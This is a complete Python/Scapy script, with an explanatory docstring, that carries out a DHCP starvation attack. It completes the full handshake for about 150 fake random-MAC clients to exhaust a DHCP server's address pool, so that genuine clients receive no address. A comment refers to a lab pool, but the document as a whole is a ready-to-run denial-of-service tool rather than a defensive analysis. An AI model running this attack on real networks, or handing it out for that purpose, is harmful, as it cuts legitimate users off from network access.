"""
DHCP starvation attack.

Unlike a plain DISCOVER flood, this completes the full DHCP handshake
(DISCOVER -> OFFER -> REQUEST -> ACK) for each fake client, so the server
commits a real lease and the address pool is drained. Once the pool is empty,
genuine clients get "no address available".

Each fake client uses a fresh random MAC and sets the broadcast flag, so the
server broadcasts its replies: the fake MACs are not real NICs, so a unicast
reply would never come back to us.

A DHCP server typically ping-checks an address before offering it, so offers
arrive a second or two after each DISCOVER rather than instantly. So a single
sniffer runs the whole time and answers each OFFER with a REQUEST the moment it
arrives, instead of sending in bursts and listening in fixed windows. Pace the
DISCOVERs gently so the server keeps up; the run then takes roughly
clients * delay seconds, plus a short settle for the last replies.
"""

import random
import time

from scapy.all import BOOTP, DHCP, Ether, IP, UDP, AsyncSniffer, sendp

iface = "eth0"
clients = 150      # fake clients to create (more than the lab pool of ~100)
delay = 0.2        # seconds between DISCOVERs; slow enough for the server to answer each
settle = 20        # seconds to keep answering offers after the last DISCOVER

xid_to_mac = {}    # our DISCOVER xid -> the MAC that sent it, so we can match replies
taken = set()      # addresses the server ACKed to us (one per drained lease)


def random_mac():
    # locally administered unicast (0x02) so we never collide with a real vendor MAC
    return bytes([0x02] + [random.randrange(256) for _ in range(5)])


def send(mac, xid, options):
    sendp(
        Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
        / IP(src="0.0.0.0", dst="255.255.255.255")
        / UDP(sport=68, dport=67)
        / BOOTP(chaddr=mac, xid=xid, flags=0x8000)   # ask the server to broadcast its reply
        / DHCP(options=options + ["end"]),
        iface=iface, verbose=False,
    )


def option(packet, name):
    for opt in packet[DHCP].options:
        if isinstance(opt, tuple) and opt[0] == name:
            return opt[1]
    return None


def on_reply(packet):
    # only server->client DHCP (BOOTREPLY) whose xid is one of ours
    if DHCP not in packet or packet[BOOTP].op != 2 or packet[BOOTP].xid not in xid_to_mac:
        return
    mac = xid_to_mac[packet[BOOTP].xid]
    msg_type = option(packet, "message-type")

    if msg_type == 2:        # OFFER -> claim it with a REQUEST
        send(mac, packet[BOOTP].xid, [
            ("message-type", "request"),
            ("requested_addr", packet[BOOTP].yiaddr),
            ("server_id", option(packet, "server_id")),
        ])
    elif msg_type == 5:      # ACK -> the lease is now ours
        taken.add(packet[BOOTP].yiaddr)


sniffer = AsyncSniffer(iface=iface, filter="udp and port 68", prn=on_reply, store=False)
sniffer.start()
time.sleep(1)   # let the sniffer come up before we send anything

for _ in range(clients):
    mac = random_mac()
    xid = random.getrandbits(32)
    xid_to_mac[xid] = mac
    send(mac, xid, [("message-type", "discover")])
    time.sleep(delay)

time.sleep(settle)   # keep answering the offers still trickling in
sniffer.stop()
print("sent {} discovers, grabbed {} leases".format(clients, len(taken)))

